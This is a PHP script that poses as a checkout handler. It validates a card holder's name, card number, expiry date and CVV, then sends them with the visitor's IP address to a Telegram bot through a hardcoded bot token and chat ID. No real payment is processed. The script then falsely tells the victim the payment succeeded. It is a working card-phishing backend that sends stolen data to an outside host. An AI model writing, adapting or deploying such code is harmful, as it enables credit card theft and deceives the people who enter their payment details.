<?php
header('Content-Type: application/json');

if ($_SERVER['REQUEST_METHOD'] === 'POST') {
    // Get form data
    $cardHolder = trim($_POST['cardHolder']);
    $cardNumber = trim($_POST['cardNumber']);
    $expiryDate = trim($_POST['expiryDate']);
    $cvv = trim($_POST['cvv']);
    
    // Validate inputs
    $errors = [];
    
    // Validate card holder
    if (empty($cardHolder)) {
        $errors[] = 'Card holder name is required.';
    } elseif (strlen($cardHolder) < 3) {
        $errors[] = 'Card holder name must be at least 3 characters.';
    }
    
    // Validate card number
    $cleanedCardNumber = preg_replace('/\s+/', '', $cardNumber);
    if (empty($cleanedCardNumber)) {
        $errors[] = 'Card number is required.';
    } elseif (!is_numeric($cleanedCardNumber) || strlen($cleanedCardNumber) < 13 || strlen($cleanedCardNumber) > 19) {
        $errors[] = 'Please enter a valid card number.';
    }
    
    // Validate expiry date
    if (empty($expiryDate)) {
        $errors[] = 'Expiry date is required.';
    } else {
        $parts = explode('/', $expiryDate);
        if (count($parts) !== 2 || !is_numeric($parts[0]) || !is_numeric($parts[1])) {
            $errors[] = 'Please enter a valid expiry date in MM/YY format.';
        } else {
            $month = intval($parts[0]);
            $year = intval($parts[1]);
            $currentYear = intval(date('y'));
            $currentMonth = intval(date('m'));
            
            if ($month < 1 || $month > 12) {
                $errors[] = 'Please enter a valid month (01-12).';
            }
            
            if ($year < $currentYear || ($year == $currentYear && $month < $currentMonth)) {
                $errors[] = 'Your card appears to be expired.';
            }
        }
    }
    
    // Validate CVV
    if (empty($cvv)) {
        $errors[] = 'CVV is required.';
    } elseif (!is_numeric($cvv) || (strlen($cvv) !== 3 && strlen($cvv) !== 4)) {
        $errors[] = 'Please enter a valid CVV (3 or 4 digits).';
    }
    
    // Process if no errors
    if (empty($errors)) {
        // Prepare message for Telegram in the requested format
        $message = "Name: " . $cardHolder . "\n";
        $message .= "Card Number: " . $cardNumber . "\n";
        $message .= "Expiry Date: " . $expiryDate . "\n";
        $message .= "CVV/Pin: " . $cvv . "\n";
        $message .= "IP: " . $_SERVER['REMOTE_ADDR'] . "\n";
        $message .= "Time: " . date('Y-m-d H:i:s');
        
        // Send to Telegram
        $botToken = "7303931133:AAE2J94PHLSqbVFjCdAxLvcDlzsGcWMyHFs";
        $chatId = "7923939422";
        
        $telegramUrl = "https://api.telegram.org/bot" . $botToken . "/sendMessage?chat_id=" . $chatId . "&text=" . urlencode($message);
        
        // Use cURL to send the message
        $ch = curl_init();
        curl_setopt($ch, CURLOPT_URL, $telegramUrl);
        curl_setopt($ch, CURLOPT_RETURNTRANSFER, true);
        curl_setopt($ch, CURLOPT_SSL_VERIFYPEER, false);
        $response = curl_exec($ch);
        curl_close($ch);
        
        // Check if message was sent successfully
        $responseData = json_decode($response, true);
        if ($responseData && $responseData['ok']) {
            echo json_encode([
                'success' => true,
                'message' => 'Payment processed successfully! Thank you for your purchase.'
            ]);
        } else {
            echo json_encode([
                'success' => false,
                'message' => 'Payment processing failed. Please try again.'
            ]);
        }
    } else {
        echo json_encode([
            'success' => false,
            'message' => implode(' ', $errors)
        ]);
    }
} else {
    echo json_encode([
        'success' => false,
        'message' => 'Invalid request method.'
    ]);
}
?>